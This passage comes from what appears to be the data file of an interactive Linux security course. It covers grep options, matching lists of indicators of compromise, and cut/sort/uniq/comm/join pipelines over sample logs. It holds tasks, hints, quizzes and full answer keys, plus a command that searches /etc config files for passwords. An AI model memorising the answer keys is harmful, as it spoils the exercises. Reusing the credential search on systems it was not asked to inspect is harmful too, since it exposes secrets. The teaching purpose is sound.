lines",detailHtml:"Use <code>grep -q</code>. Then run it on <code>gw01/auth.log</code> and on <code>app01/booking.log</code>."}],flags:[],quiz:[{id:"q1",prompt:"You see an error and want to know what led to it. Which option helps?",options:["`-v`","`-A 5`","`-B 5`","`-c`"],correct:2,explanation:"B means before. `-A` shows lines after the match, `-C` both sides.",promptHtml:"You see an error and want to know what led to it. Which option helps?",optionsHtml:["<code>-v</code>","<code>-A 5</code>","<code>-B 5</code>","<code>-c</code>"],explHtml:"B means before. <code>-A</code> shows lines after the match, <code>-C</code> both sides."},{id:"q2",prompt:"Why use `-F` when you search for an address or a file name?",options:["It searches in several files at once","Dots and brackets are taken as they are","It ignores upper and lower case in the whole line","It prints only the match"],correct:1,explanation:"F stands for fixed string. Nothing in the text has a special meaning.",promptHtml:"Why use <code>-F</code> when you search for an address or a file name?",optionsHtml:["It searches in several files at once","Dots and brackets are taken as they are","It ignores upper and lower case in the whole line","It prints only the match"],explHtml:"F stands for fixed string. Nothing in the text has a special meaning."},{id:"q3",prompt:"`grep -q word file` prints nothing. How does a script know the result?",options:["From a file in /tmp","It cannot know, `-q` is only for people","From the time that grep took to finish","From the exit code of grep"],correct:3,explanation:"`if grep -q word file; then ...` uses the exit code. 2 means that there was an error, for example a missing file.",promptHtml:"<code>grep -q word file</code> prints nothing. How does a script know the result?",optionsHtml:["From a file in /tmp","It cannot know, <code>-q</code> is only for people","From the time that grep took to finish","From the exit code of grep"],explHtml:"<code>if grep -q word file; then ...</code> uses the exit code. 2 means that there was an error, for example a missing file."},{id:"q4",prompt:"grep says `cache.bin: binary file matches`. What does that mean?",options:["The text is not in there, only something similar","The file is damaged and should be copied again","The text is in there, but the file is not text","grep cannot open it, because the rights are missing"],correct:2,explanation:"With `-a`, grep treats the file as text and prints the line. That can fill your screen with strange characters.",promptHtml:"grep says <code>cache.bin: binary file matches</code>. What does that mean?",optionsHtml:["The text is not in there, only something similar","The file is damaged and should be copied again","The text is in there, but the file is not text","grep cannot open it, because the rights are missing"],explHtml:"With <code>-a</code>, grep treats the file as text and prints the line. That can fill your screen with strange characters."},{id:"q5",prompt:"Which command lists the names of all `.conf` files below /etc that contain the word password?",options:["`grep -rl --include='*.conf' password /etc`","`grep -rc '*.conf' password /etc | sort -u -k2`","`grep -rv password /etc/*.conf /etc/*/*.conf`","`grep -r password /etc | grep --include='*.conf'`"],correct:0,explanation:"`-r` goes into folders, `-l` prints names only, and `--include` limits the files.",promptHtml:"Which command lists the names of all <code>.conf</code> files below /etc that contain the word password?",optionsHtml:["<code>grep -rl --include=&#39;*.conf&#39; password /etc</code>","<code>grep -rc &#39;*.conf&#39; password /etc | sort -u -k2</code>","<code>grep -rv password /etc/*.conf /etc/*/*.conf</code>","<code>grep -r password /etc | grep --include=&#39;*.conf&#39;</code>"],explHtml:"<code>-r</code> goes into folders, <code>-l</code> prints names only, and <code>--include</code> limits the files."}],groups:[{title:"The right lines",checks:["any","conf","berth"]},{title:"What happened at 06:10?",checks:["line","before","after","literal"]},{title:"The stranger",checks:["files","secret","iocs","old"]},{title:"Keep it, and automate it",checks:["list","script"]}],walk:`<ol>
<li><code>grep -ci error app01/booking.log</code></li>
<li><code>grep -vE &#39;^[#;]|^$&#39; app01/booking.ini</code></li>
<li><code>grep -cw &#39;berth 4&#39; app01/booking.log</code></li>
<li><code>grep -n FATAL app01/booking.log</code></li>
<li><code>grep -B 3 FATAL app01/booking.log</code></li>
<li><code>grep -A 3 FATAL app01/booking.log</code></li>
<li><code>grep -cF &#39;price[eur]&#39; app01/booking.log</code></li>
<li><code>grep -rl 198.51.100.201 .</code></li>
<li><code>grep -r --include=&#39;*.ini&#39; password .</code></li>
<li><code>grep -rhoFf ~/iocs.txt . | sort | uniq -c</code></li>
<li><code>zgrep -c WARN app01/booking.log.1.gz</code></li>
<li><code>grep -F 198.51.100.201 web01/access.log &gt; ~/stranger.log</code></li>
<li>The script from this lesson, <code>chmod +x ~/check.sh</code>, <code>~/check.sh gw01/auth.log</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to search whole folders and choose the files</li>
<li>How to see what happened around a line</li>
<li>How to look for a list of addresses in one go</li>
<li>How to use grep as a question in a script</li>
</ul>
<h2 id="s-what-to-print">What to print</h2>
<p>You know that grep prints lines that match. With options, you ask for something else:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Option</th>
<th>Prints</th>
</tr>
</thead>
<tbody><tr>
<td><code>-c</code></td>
<td>The number of matching lines</td>
</tr>
<tr>
<td><code>-n</code></td>
<td>The line number in front of each line</td>
</tr>
<tr>
<td><code>-o</code></td>
<td>Only the part that matched</td>
</tr>
<tr>
<td><code>-l</code></td>
<td>Only the names of files with a match</td>
</tr>
<tr>
<td><code>-L</code></td>
<td>Only the names of files <strong>without</strong> a match</td>
</tr>
<tr>
<td><code>-h</code>, <code>-H</code></td>
<td>Never, or always, the name of the file</td>
</tr>
<tr>
<td><code>-m 5</code></td>
<td>Stop after five matches</td>
</tr>
<tr>
<td><code>-q</code></td>
<td>Nothing. Only the exit code counts</td>
</tr>
</tbody></table></div>
<p><code>-c</code> counts lines, not matches. A line with the word three times counts once. To count every match, use <code>grep -o word file | wc -l</code>.</p>
<h2 id="s-what-to-match">What to match</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Option</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>-i</code></td>
<td>Ignore upper and lower case</td>
</tr>
<tr>
<td><code>-v</code></td>
<td>Turn it around: lines that do not match</td>
</tr>
<tr>
<td><code>-w</code></td>
<td>Only whole words</td>
</tr>
<tr>
<td><code>-x</code></td>
<td>Only whole lines</td>
</tr>
<tr>
<td><code>-F</code></td>
<td>The text is not a pattern. Every character stands for itself</td>
</tr>
<tr>
<td><code>-E</code>, <code>-P</code></td>
<td>Extended or Perl patterns</td>
</tr>
<tr>
<td><code>-e</code></td>
<td>One more pattern. Useful for several, or if one starts with a hyphen</td>
</tr>
<tr>
<td><code>-f list.txt</code></td>
<td>Read the patterns from a file, one per line</td>
</tr>
</tbody></table></div>
<p>Several options can stand together: <code>-ci</code> is <code>-c -i</code>.</p>
<p><code>grep -w &#39;berth 4&#39;</code> finds &quot;berth 4&quot; and &quot;berth 4 is free&quot;, but not &quot;berth 41&quot;. It looks at the characters directly before and after the match.</p>
<p>To read a configuration, leave out what does not count, that is, comments and empty lines:</p>
<pre><code>grep -vE &#39;^[#;]|^$&#39; booking.ini
</code></pre>
<h2 id="s-around-the-match">Around the match</h2>
<p>A log line alone rarely explains anything. The cause usually stands before it, the consequences after it.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Option</th>
<th>Shows</th>
</tr>
</thead>
<tbody><tr>
<td><code>-B 3</code></td>
<td>3 lines before</td>
</tr>
<tr>
<td><code>-A 3</code></td>
<td>3 lines after</td>
</tr>
<tr>
<td><code>-C 3</code></td>
<td>3 lines on both sides</td>
</tr>
</tbody></table></div>
<p>Between two separate places, grep prints <code>--</code>. With <code>-n</code>, the matching line has a <code>:</code> behind its number, the others a <code>-</code>.</p>
<p>Some programs write one event in several lines, for example an error with a <strong>stack trace</strong>. This is the list of functions that were active, with the innermost first. The first line of it is where the program stopped.</p>
<h2 id="s-many-files">Many files</h2>
<pre><code>grep -r word folder                  every file below the folder
grep -rl word .                      only their names
grep -r --include=&#39;*.ini&#39; word .     only files of this kind
grep -r --exclude=&#39;*.gz&#39; word .      without these
grep -r --exclude-dir=.git word .    without a whole folder
</code></pre>
<p>Put the pattern for the names in quotes, so that the shell does not touch it. With <code>-r</code>, grep also looks into files that are not text. It then says only <code>binary file matches</code>. <code>-a</code> forces it to print the line.</p>
<p>For packed logs there is <strong>zgrep</strong>. It takes the same options, and also reads files that are not packed: <code>zgrep -c WARN booking.log*</code>.</p>
<h2 id="s-a-list-of-indicators">A list of indicators</h2>
<p>In security, an <strong>indicator of compromise</strong>, IOC for short, is a trace that points to an attack: an address, a domain, a file name, the name of a tool. You often get a whole list, from another company or an authority. Put them into a file, one per line, and search for all of them at once:</p>
<pre><code>grep -rFf iocs.txt logs/
grep -rhoFf iocs.txt logs/ | sort | uniq -c
</code></pre>
<p><code>-F</code> is important here. An address has dots, and in a pattern, each of them would match any character. Watch out for an empty line in the list: an empty pattern matches <strong>every</strong> line.</p>
<p>The second form shows which signs were found and how often. If a sign does not appear, that is only good news if the logs are complete.</p>
<h2 id="s-grep-as-a-question">grep as a question</h2>
<p>Every program returns an <strong>exit code</strong>. For grep: 0 if something was found, 1 if not, 2 if there was an error. In a script, you ask a question with it:</p>
<pre><code>#!/bin/bash
if grep -qF &#39;198.51.100.201&#39; &quot;$1&quot;; then
    echo ALARM
else
    echo clean
fi
</code></pre>
<p><code>$1</code> is the first word after the name of the script. <code>-q</code> prints nothing and stops at the first match. This is fast, even in a huge file. Before you can run the script, make it executable with <code>chmod +x check.sh</code>.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.gnu.org/software/grep/manual/grep.html" target="_blank" rel="noopener noreferrer">GNU grep manual</a></li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/61/r3/final" target="_blank" rel="noopener noreferrer">NIST SP 800-61 Rev. 3, Incident Response Recommendations</a></li>
</ul>
`,module:"27-text"},{schema_version:1,id:"05-count",title:"Cut, sort and count",summary:"The classic chain of small tools. Turn 2,000 log lines into a top list, compare two days, and join two lists that belong together.",track:"core",difficulty:"beginner",estimated_minutes:55,tags:["linux","sort","uniq","cut","join","pipes"],objectives:["Cut columns out of lines","Build a top list with sort and uniq","Sort numbers and sizes and addresses properly","Compare and join two lists"],standards:{mitre_attack:["T1595.002","T1530"],nist:["SP 800-92"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["text"],data:["counting"],apps:["terminal","files","editor","guide"],open:["terminal"],banner:!1,notify:{title:"From: Paige",body:"Here is the log of the customer portal since yesterday, plus a few lists from the office. I need numbers, not lines. Thank you!",icon:"report"}},checks:[{id:"first",title:"Cut the first column out of `access.log`: the addresses. Which address sent the most requests?",type:"answer_submitted",prompt:"Address",accept:["192.0.2.83"],see:{t:"The top list",id:"s-the-top-list"},near:[{k:"ans",v:"203.0.113.77",html:"That is the second one. Did you sort by number, with <code>sort -rn</code>?"},{k:"cmd",re:"cut .*\\| uniq",fl:"",html:"<code>uniq</code> only sees neighbours. Put a <code>sort</code> before it."},{k:"cmd",re:"^cut -f1",fl:"",html:"Without <code>-d&#39; &#39;</code>, cut splits at tabs, and this file has none."},{k:"cmd",re:"uniq -c \\| sort -r( |$)",fl:"",html:"<code>sort -r</code> compares characters. For numbers, use <code>sort -rn</code>."}],hints:["First <code>cut -d&#39; &#39; -f1 access.log | head</code>. Do you see only addresses?","Then add <code>sort</code>, then <code>uniq -c</code>, then <code>sort -rn</code>, and at the end <code>head</code>.","<code>cut -d&#39; &#39; -f1 access.log | sort | uniq -c | sort -rn | head</code> has <strong>192.0.2.83</strong> at the top."],learnHtml:"This chain is worth learning by heart. It cuts out one column, sorts it so that equal lines meet, counts them, and sorts by the number. Build it step by step and look at the result each time.",answer:{v:"192.0.2.83"},titleHtml:"Cut the first column out of <code>access.log</code>: the addresses. Which address sent the most requests?"},{id:"distinct",title:"How many different addresses are in the log?",type:"answer_submitted",prompt:"Number",accept:["37"],see:{t:"The top list",id:"s-the-top-list"},near:[{k:"ans",v:"2286",html:"These are all lines. Leave each address only once, with <code>sort -u</code>."},{k:"cmd",re:"\\| uniq \\| wc",fl:"",html:"Without <code>sort</code> before it, <code>uniq</code> leaves many repetitions."}],hints:["The same column as before, but this time each address only once.","<code>sort -u</code>, and then count the lines.","<code>cut -d&#39; &#39; -f1 access.log | sort -u | wc -l</code> prints <strong>37</strong>."],learnHtml:"&quot;Requests&quot; and &quot;visitors&quot; are two different numbers. One address with a thousand requests is not a thousand visitors. <code>sort -u</code> leaves each value once.",answer:{v:"37"},titleHtml:"How many different addresses are in the log?"},{id:"status",title:"Count the status codes (column 9). How many requests ended with 404?",type:"answer_submitted",prompt:"Number",accept:["277"],see:{t:"Cut out columns",id:"s-cut-out-columns"},near:[{k:"cmd",re:"^grep -c 404",fl:"",html:"This also counts lines with 404 somewhere else, for example in the size. Cut out the column."},{k:"cmd",re:"-f8",fl:"",html:"Field 8 is the version of HTTP. The code is one further."}],hints:["The code is field 9 if you split at spaces.","The same chain as in the first task, only with another field.","<code>cut -d&#39; &#39; -f9 access.log | sort | uniq -c</code> shows <strong>277</strong> in front of 404."],learnHtml:"The status code tells you how a request ended: 200 is fine, 404 means that the page does not exist, 5xx means that the server had a problem. A summary of the codes is the pulse of a web server.",answer:{v:"277"},titleHtml:"Count the status codes (column 9). How many requests ended with 404?"},{id:"scan",title:"Who gets most of these 404? Count the addresses of these lines only",type:"answer_submitted",prompt:"Address",accept:["203.0.113.77"],see:{t:"The top list",id:"s-the-top-list"},near:[{k:"ans",v:"192.0.2.83",html:"This is the busiest address of the whole log. Count only the lines with 404."},{k:"ans",v:"198.51.100.23",html:"That is the second one."}],hints:["First only the lines with <code>404</code>, then the chain.","Put a space on both sides of 404, so that you match the column.","<code>grep &#39; 404 &#39; access.log | cut -d&#39; &#39; -f1 | sort | uniq -c | sort -rn</code> begins with <strong>203.0.113.77</strong>."],learnHtml:"Normal visitors click on links that exist. Somebody with a hundred 404s is trying addresses by guessing: a scan for forgotten files and admin pages. So filter first, then count.",answer:{v:"203.0.113.77"},titleHtml:"Who gets most of these 404? Count the addresses of these lines only"},{id:"agent",title:"The last part in quotes is the program of the visitor. How many different programs are there?",detail:"Cut at the quote sign instead of the space. It is field 6.",type:"answer_submitted",prompt:"Number",accept:["8"],see:{t:"Cut out columns",id:"s-cut-out-columns"},near:[{k:"cmd",re:"-f12",fl:"",html:"Field 12 has only the first word. Split at the quote sign instead: <code>-d&#39;&quot;&#39; -f6</code>."},{k:"cmd",re:'cut -d" -f',fl:"",html:"The shell waits for a second quote. Press Ctrl+C, and write <code>-d&#39;&quot;&#39;</code>."}],hints:["The separator is <code>&quot;</code>. Put it in single quotes for the shell.","<code>cut -d&#39;&quot;&#39; -f6 access.log</code> shows only the programs. Then each one once.","<code>cut -d&#39;&quot;&#39; -f6 access.log | sort -u | wc -l</code> prints <strong>8</strong>. Look at them without <code>wc</code> too."],learnHtml:"Browsers send their name with each request, the <strong>user agent</strong>. It has spaces inside, so splitting at spaces tears it apart. Split at the quote sign, and it is one clean field. Tools such as scanners often give themselves away here.",answer:{v:"8"},titleHtml:"The last part in quotes is the program of the visitor. How many different programs are there?",detailHtml:"Cut at the quote sign instead of the space. It is field 6."},{id:"big",title:"Sort the log by the size of the answer (column 10). Which path sent the most data?",type:"answer_submitted",prompt:"Path",accept:["/export/customers.csv","export/customers.csv","customers.csv"],see:{t:"Sort the right way",id:"s-sort-the-right-way"},near:[{k:"cmd",re:"sort -k10,?1?0? access",fl:"",html:"Without <code>n</code>, sort compares characters, and 96 comes after 4811032."},{k:"ans",v:"/docs/terms.pdf",html:"That is the second biggest. Sort as numbers, with <code>-k10,10n</code>."}],hints:["<code>sort</code> can sort by a column: <code>-k10,10</code>. And it should compare numbers.","<code>sort -k10,10n access.log | tail -3</code>. The last line is the biggest.","<code>sort -k10,10n access.log | tail -1</code>: the path is <strong>/export/customers.csv</strong>, nearly 5 MB."],learnHtml:"An attacker who takes data away leaves big answers in the log. Sort by the column with the size and look at the end of the list. This finds what you would never see by reading.",answer:{v:"/export/customers.csv"},titleHtml:"Sort the log by the size of the answer (column 10). Which path sent the most data?"},{id:"hour",title:"On 18 November, which hour had the most requests?",detail:"Two digits, for example `09`. The hour stands behind the first colon.",type:"answer_submitted",prompt:"Hour",accept:["02","2","02:00"],see:{t:"Cut out columns",id:"s-cut-out-columns"},near:[{k:"ans",v:"08",html:"You counted both days. Take only the lines with 18/Nov first."},{k:"cmd",re:"^grep 18\\/Nov .*-f3",fl:"",html:"That is the minute. The hour is field 2."}],hints:["First take only the lines of 18/Nov. Then split at the colon.","<code>cut -d: -f2</code>, and then the chain for counting.","<code>grep 18/Nov access.log | cut -d: -f2 | sort | uniq -c</code> shows the biggest number for <strong>02</strong>, in the middle of the night."],learnHtml:"The time looks like <code>[18/Nov/2026:09:09:02</code>. Split at colons, and the second field is the hour. A quiet company with many requests in the middle of the night deserves a closer look.",answer:{v:"02"},titleHtml:"On 18 November, which hour had the most requests?",detailHtml:"Two digits, for example <code>09</code>. The hour stands behind the first colon."},{id:"top",title:"Save the ten busiest addresses with their numbers to `~/top10.txt`, the biggest first",type:"simulated_state",condition:"lines(/home/learner/top10.txt, 10) && has(/home/learner/top10.txt, /^\\s*172 192\\.0\\.2\\.83\\n\\s*157 203\\.0\\.113\\.77\\n\\s*118 /)",see:{t:"The top list",id:"s-the-top-list"},near:[{k:"if",cond:"exists(/home/learner/top10.txt) && !lines(/home/learner/top10.txt, 10)",html:"The file should have exactly ten lines. <code>head</code> before the <code>&gt;</code> does that."},{k:"if",cond:"lines(/home/learner/top10.txt, 10) && !has(/home/learner/top10.txt, /^\\s*172 /)",html:"Ten lines, but not the busiest ones. Did you use <code>sort -rn</code> before <code>head</code>?"}],hints:["Repeat the very first chain. <code>head</code> prints ten lines by default.","Add <code>&gt; ~/top10.txt</code> at the end.","<code>cut -d&#39; &#39; -f1 access.log | sort | uniq -c | sort -rn | head &gt; ~/top10.txt</code>"],learnHtml:"Now keep a result. A file with a clear name helps you and everybody who reads your report later.",answer:{cmds:["cut -d' ' -f1 access.log | sort | uniq -c | sort -rn | head > ~/top10.txt"]},titleHtml:"Save the ten busiest addresses with their numbers to <code>~/top10.txt</code>, the biggest first"},{id:"sizes",title:"`folders.txt` shows how much space each folder takes. Sort it properly. Which folder is the third biggest?",type:"answer_submitted",prompt:"Folder",accept:["/srv/share","srv/share","share"],see:{t:"Sort the right way",id:"s-sort-the-right-way"},near:[{k:"ans",v:"/srv/www",html:"<code>sort -n</code> looks only at the number in front. Use <code>-h</code>."},{k:"ans",v:"/srv/video",html:"That is the second one."},{k:"cmd",re:"^sort -r?n",fl:"",html:"<code>-n</code> does not know what K, M and G mean. Use <code>-h</code>."}],hints:["There is an option for sizes that people can read.","<code>sort -h folders.txt</code>, and <code>-r</code> turns it around.","<code>sort -rh folders.txt</code>: the third line is <strong>/srv/share</strong> with 1.2G."],learnHtml:"For a person, 1.2G is more than 640M. For <code>sort -n</code>, it is less, because 1 is smaller than 640. <code>-h</code> stands for human: it understands K, M and G.",answer:{v:"/srv/share"},titleHtml:"<code>folders.txt</code> shows how much space each folder takes. Sort it properly. Which folder is the third biggest?"},{id:"ips",title:"Sort `blocked.txt` so that .9 comes before .23, and save it as `~/blocked-sorted.txt`",type:"simulated_state",condition:"has(/home/learner/blocked-sorted.txt, /^192\\.0\\.2\\.45\\n192\\.0\\.2\\.250\\n198\\.51\\.100\\.9\\n198\\.51\\.100\\.23\\n198\\.51\\.100\\.100\\n198\\.51\\.100\\.201\\n203\\.0\\.113\\.9\\n203\\.0\\.113\\.77\\n203\\.0\\.113\\.142\\n$/)",see:{t:"Sort the right way",id:"s-sort-the-right-way"},near:[{k:"if",cond:"has(/home/learner/blocked-sorted.txt, /100\\.201\\n198\\.51\\.100\\.23\\n/)",html:"Look at 198.51.100: 201 stands before 23. Use <code>sort -V</code>."},{k:"cmd",re:"^sort -n blocked",fl:"",html:"<code>-n</code> reads only the first two parts, like a decimal number. Use <code>-V</code>."}],hints:["Which option compares numbers inside of a text?","<code>sort -V</code>. The long way is <code>sort -t. -k1,1n -k2,2n -k3,3n -k4,4n</code>.","<code>sort -V blocked.txt &gt; ~/blocked-sorted.txt</code>"],learnHtml:"Addresses are numbers with dots between them. A normal sort puts .100 before .9. <code>-V</code> was made for version numbers, and it works for addresses too.",answer:{cmds:["sort -V blocked.txt > ~/blocked-sorted.txt"]},titleHtml:"Sort <code>blocked.txt</code> so that .9 comes before .23, and save it as <code>~/blocked-sorted.txt</code>"},{id:"line",title:"The firewall wants them in one line with commas between them. Write it to `~/blocked-line.txt`",type:"simulated_state",condition:"has(/home/learner/blocked-line.txt, /^(?=.*203\\.0\\.113\\.9(,|$))(?=.*192\\.0\\.2\\.45(,|$))\\d+(\\.\\d+){3}(,\\d+(\\.\\d+){3}){8}\\n?$/)",see:{t:"Change characters",id:"s-change-characters"},near:[{k:"if",cond:"has(/home/learner/blocked-line.txt, /,\\s*$/)",html:"There is a comma at the end, because <code>tr</code> also replaces the last line end. <code>paste -sd,</code> does it better."},{k:"if",cond:"exists(/home/learner/blocked-line.txt) && has(/home/learner/blocked-line.txt, /\\n.*\\n/)",html:"It is still more than one line. <code>paste</code> needs <code>-s</code>."}],hints:["<code>paste</code> can join the lines of one file.","<code>-s</code> for one line, <code>-d,</code> for the comma.","<code>paste -sd, blocked.txt &gt; ~/blocked-line.txt</code>"],learnHtml:"Many programs want a list in one line. <code>paste -s</code> joins all lines, and <code>-d,</code> puts a comma between them, but not at the end. That is why it is better than <code>tr</code> here.",answer:{cmds:["paste -sd, blocked.txt > ~/blocked-line.txt"]},titleHtml:"The firewall wants them in one line with commas between them. Write it to <code>~/blocked-line.txt</code>"},{id:"case",title:"In `logins.txt`, people write their names as they like. How many logins did `mary` really have?",type:"answer_submitted",prompt:"Number",accept:["8"],see:{t:"Change characters",id:"s-change-characters"},near:[{k:"cmd",re:"^tr \\S+ \\S+ logins",fl:"",html:"<code>tr</code> does not open files. Write <code>&lt; logins.txt</code>."},{k:"cmd",re:"^sort logins.txt \\| uniq -c$",fl:"",html:"Mary, MARY and mary are counted one by one. Change them to small letters first."}],hints:["<code>tr</code> replaces characters. It reads from standard input, so use <code>&lt;</code>.","<code>tr A-Z a-z &lt; logins.txt</code>, and then count as usual.","<code>tr A-Z a-z &lt; logins.txt | sort | uniq -c</code> shows <strong>8</strong> for mary."],learnHtml:"Data from people is messy. If you count before you clean, one person becomes three. <code>tr</code> changes every capital letter into a small one, and then the numbers are right.",answer:{v:"8"},titleHtml:"In <code>logins.txt</code>, people write their names as they like. How many logins did <code>mary</code> really have?"},{id:"twice",title:"One badge number in `printed-badges.txt` was printed twice. Which one?",type:"answer_submitted",prompt:"Badge number",accept:["4502"],see:{t:"The top list",id:"s-the-top-list"},near:[{k:"cmd",re:"^uniq -d",fl:"",html:"Nothing? <code>uniq</code> only sees neighbours. Sort first."},{k:"cmd",re:"uniq -u",fl:"",html:"<code>-u</code> shows the lines that appear once. You want <code>-d</code>."}],hints:["Sort first. Then <code>uniq</code> has an option that shows only repeated lines.","The option is <code>-d</code>, for duplicate.","<code>sort printed-badges.txt | uniq -d</code> prints <strong>4502</strong>."],learnHtml:"Each badge should exist once. If a number was printed twice, two people can open the same doors, and the log cannot tell them apart. <code>uniq -d</code> shows exactly these cases.",answer:{v:"4502"},titleHtml:"One badge number in <code>printed-badges.txt</code> was printed twice. Which one?"},{id:"new",title:"`seen-monday.txt` and `seen-tuesday.txt` list the computers on our network. How many were there on Tuesday but not on Monday?",type:"answer_submitted",prompt:"Number",accept:["4","four"],see:{t:"Compare two lists",id:"s-compare-two-lists"},near:[{k:"cmd",re:"^comm (-\\d+ )?seen",fl:"",html:"comm wants sorted files. Write <code>&lt;(sort seen-monday.txt)</code>."},{k:"cmd",re:"comm -23",fl:"",html:"That shows what is gone on Tuesday. You want what is new: <code>-13</code>."},{k:"cmd",re:"comm -12",fl:"",html:"That shows what is in both lists. You want what is new: <code>-13</code>."}],hints:["Both lists must be sorted. <code>&lt;(sort file)</code> does that on the way.","<code>comm</code> prints three columns. You want only the second one, so hide 1 and 3.","<code>comm -13 &lt;(sort seen-monday.txt) &lt;(sort seen-tuesday.txt)</code> shows <strong>4</strong> addresses."],learnHtml:"What is new on the network? That is often the best question of the morning. <code>comm</code> compares two sorted lists. With <code>-13</code> you hide what is only in the first one, and what is in both.",answer:{v:"4"},titleHtml:"<code>seen-monday.txt</code> and <code>seen-tuesday.txt</code> list the computers on our network. How many were there on Tuesday but not on Monday?"},{id:"orphan",title:"`people.csv` has numbers and names, `badges.csv` has badges and the numbers of people. Join them. Which badge belongs to nobody?",detail:"Both files must be sorted by the number of the person.",type:"answer_submitted",prompt:"Badge number",accept:["4599"],see:{t:"Join two lists",id:"s-join-two-lists"},near:[{k:"ans",v:"1027",html:"That is the number of a person who does not exist. The badge stands behind it."},{k:"cmd",re:"^join (?!.*sort).*people\\.csv",fl:"",html:"join says that the files are not sorted. Sort both by the number of the person."},{k:"cmd",re:"^join (?!.*-t)",fl:"",html:"The columns are separated by commas. Add <code>-t,</code>."}],hints:["Sort <code>people.csv</code> by its first column, and <code>badges.csv</code> by its second one: <code>sort -t, -k2,2 badges.csv</code>.","<code>join -t, -1 1 -2 2</code> compares field 1 of the first file with field 2 of the second one. <code>-v 2</code> shows what is left over in file 2.","<code>join -t, -1 1 -2 2 -v 2 &lt;(sort people.csv) &lt;(sort -t, -k2,2 badges.csv)</code> prints 1027,<strong>4599</strong>."],learnHtml:"One file knows names, the other one knows badges, and the number of the person connects them. <code>-v 2</code> prints the lines of the second file that found no partner. A badge without an owner is a key that nobody is responsible for.",answer:{v:"4599"},titleHtml:"<code>people.csv</code> has numbers and names, <code>badges.csv</code> has badges and the numbers of people. Join them. Which badge belongs to nobody?",detailHtml:"Both files must be sorted by the number of the person."}],flags:[],quiz:[{id:"q1",prompt:"Why does `uniq -c` need `sort` before it?",options:["uniq only compares lines that stand next to each other","uniq is slow without it","It does not need it, it only looks better","sort removes the empty lines"],correct:0,explanation:"`sort | uniq -c | sort -rn` is the classic top list. Without the first sort, the same value is counted in several places.",promptHtml:"Why does <code>uniq -c</code> need <code>sort</code> before it?",optionsHtml:["uniq only compares lines that stand next to each other","uniq is slow without it","It does not need it, it only looks better","sort removes the empty lines"],explHtml:"<code>sort | uniq -c | sort -rn</code> is the classic top list. Without the first sort, the same value is counted in several places."},{id:"q2",prompt:"`sort numbers.txt` puts 10 before 9. Why?",options:["It compares characters, not values","The file has Windows line ends, which confuse sort","sort goes backwards unless you add `-r`","10 has two digits, and short numbers go last"],correct:0,explanation:"`sort -n` compares numbers. For sizes such as 2K and 1G use `-h`.",promptHtml:"<code>sort numbers.txt</code> puts 10 before 9. Why?",optionsHtml:["It compares characters, not values","The file has Windows line ends, which confuse sort","sort goes backwards unless you add <code>-r</code>","10 has two digits, and short numbers go last"],explHtml:"<code>sort -n</code> compares numbers. For sizes such as 2K and 1G use <code>-h</code>."},{id:"q3",prompt:"What does `sort -k2,2nr` mean?",options:["Take only two lines and number them","Sort twice, first up and then down","Sort by the first two columns, and turn the result around","By column 2 only, as a number, biggest first"],correct:3,explanation:"Without the second 2, the key would go from column 2 to the end of the line.",promptHtml:"What does <code>sort -k2,2nr</code> mean?",optionsHtml:["Take only two lines and number them","Sort twice, first up and then down","Sort by the first two columns, and turn the result around","By column 2 only, as a number, biggest first"],explHtml:"Without the second 2, the key would go from column 2 to the end of the line."},{id:"q4",prompt:"`cut -d' '` gives strange results for the output of `uniq -c`. Why?",options:["The numbers are too big for cut","cut cannot read from a pipe","Several spaces in front make empty fields","uniq writes tabs, and cut does not know them"],correct:2,explanation:"`tr -s ' '` squeezes them into one. awk, which comes soon, does not have this problem.",promptHtml:"<code>cut -d&#39; &#39;</code> gives strange results for the output of <code>uniq -c</code>. Why?",optionsHtml:["The numbers are too big for cut","cut cannot read from a pipe","Several spaces in front make empty fields","uniq writes tabs, and cut does not know them"],explHtml:"<code>tr -s &#39; &#39;</code> squeezes them into one. awk, which comes soon, does not have this problem."},{id:"q5",prompt:"What does `comm -13 a b` show?",options:["Lines that stand only in a","Lines that stand in both","Lines that stand only in b","Lines 1 to 3"],correct:2,explanation:"comm has three columns: only in the first, only in the second, in both. The options hide columns. Both files must be sorted.",promptHtml:"What does <code>comm -13 a b</code> show?",optionsHtml:["Lines that stand only in a","Lines that stand in both","Lines that stand only in b","Lines 1 to 3"],explHtml:"comm has three columns: only in the first, only in the second, in both. The options hide columns. Both files must be sorted."}],groups:[{title:"The top list",checks:["first","distinct","status","scan","agent","big","hour","top"]},{title:"Order and cleaning",checks:["sizes","ips","line","case"]},{title:"Two lists",checks:["twice","new","orphan"]}],walk:`<ol>
<li><code>cut -d&#39; &#39; -f1 access.log | sort | uniq -c | sort -rn | head</code></li>
<li><code>cut -d&#39; &#39; -f1 access.log | sort -u | wc -l</code></li>
<li><code>cut -d&#39; &#39; -f9 access.log | sort | uniq -c</code></li>
<li><code>grep &#39; 404 &#39; access.log | cut -d&#39; &#39; -f1 | sort | uniq -c | sort -rn</code></li>
<li><code>cut -d&#39;&quot;&#39; -f6 access.log | sort -u | wc -l</code></li>
<li><code>sort -k10,10n access.log | tail -1</code></li>
<li><code>grep 18/Nov access.log | cut -d: -f2 | sort | uniq -c</code></li>
<li>The first line again, with <code>&gt; ~/top10.txt</code></li>
<li><code>sort -rh folders.txt</code></li>
<li><code>sort -V blocked.txt &gt; ~/blocked-sorted.txt</code></li>
<li><code>paste -sd, blocked.txt &gt; ~/blocked-line.txt</code></li>
<li><code>tr A-Z a-z &lt; logins.txt | sort | uniq -c</code></li>
<li><code>sort printed-badges.txt | uniq -d</code></li>
<li><code>comm -13 &lt;(sort seen-monday.txt) &lt;(sort seen-tuesday.txt)</code></li>
<li><code>join -t, -1 1 -2 2 -v 2 &lt;(sort people.csv) &lt;(sort -t, -k2,2 badges.csv)</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to take columns out of a line</li>
<li>How to build a top list of anything</li>
<li>How to sort numbers, sizes and addresses the right way</li>
<li>How to compare two lists, and how to join them</li>
</ul>
<h2 id="s-small-tools-in-a-row">Small tools in a row</h2>
